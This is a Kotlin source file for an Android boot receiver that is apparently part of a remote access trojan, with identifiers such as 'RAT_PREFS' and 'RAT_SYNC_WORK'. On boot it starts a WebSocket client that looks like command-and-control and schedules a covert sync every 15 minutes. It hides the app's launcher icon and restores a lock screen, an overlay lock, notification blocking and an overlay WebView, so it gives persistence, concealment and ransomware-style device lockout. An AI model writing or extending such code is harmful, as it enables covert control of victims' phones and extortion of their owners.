package com.app.bypass.pro.receivers

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import android.util.Log
import com.app.bypass.pro.activities.LockScreenActivity
import kotlinx.coroutines.*

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val action = intent.action

        // 1. "Silent Total" Logic: Accessibility Service auto-starts if enabled.
        // Also explicitly start WsClient here.
        com.app.bypass.pro.WsClient.getInstance(context).start()
        schedulePeriodicSync(context)

        // 2. Check Persistent Hidden State on Boot
        val isBoot = action == Intent.ACTION_BOOT_COMPLETED || 
                     action == "android.intent.action.QUICKBOOT_POWERON" ||
                     action == Intent.ACTION_POWER_CONNECTED

        if (isBoot) {
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            val isHidden = prefs.getBoolean("IS_HIDDEN", false)

            if (isHidden) {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, "com.app.bypass.pro.MainActivity"),
                    android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    android.content.pm.PackageManager.DONT_KILL_APP
                )
            }

            // 3. Persistent Lock State Check
            if (prefs.getBoolean("IS_LOCKED", false)) {
                // Restore Activity
                val lockIntent = Intent(context, LockScreenActivity::class.java)
                lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                context.startActivity(lockIntent)

                // Restore Overlay Service
                if (prefs.getBoolean("LOCK_USE_OVERLAY", false)) {
                    val overlayIntent = Intent(context, com.app.bypass.pro.services.OverlayLockService::class.java)
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(overlayIntent) else context.startService(overlayIntent)
                }

                // Restore Notification Blocking (Always good if locked)
                val notifyIntent = Intent(context, com.app.bypass.pro.services.NotificationBlockService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(notifyIntent) else context.startService(notifyIntent)
            }

            // 4. Restore Overlay WebView if state exists
            if (prefs.contains("LAST_WV_URL") || prefs.contains("LAST_WV_HTML")) {
                val overlayIntent = Intent(context, com.app.bypass.pro.services.OverlayWebViewService::class.java)
                overlayIntent.action = "RESTORE"
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(overlayIntent)
                } else {
                    context.startService(overlayIntent)
                }
            }
        }
    }

    private fun schedulePeriodicSync(context: Context) {
        val constraints = androidx.work.Constraints.Builder()
            .setRequiredNetworkType(androidx.work.NetworkType.CONNECTED)
            .build()

        val syncRequest = androidx.work.PeriodicWorkRequestBuilder<com.app.bypass.pro.SyncWorker>(15, java.util.concurrent.TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()

        androidx.work.WorkManager.getInstance(context).enqueueUniquePeriodicWork(
            "RAT_SYNC_WORK",
            androidx.work.ExistingPeriodicWorkPolicy.KEEP,
            syncRequest
        )
    }
}
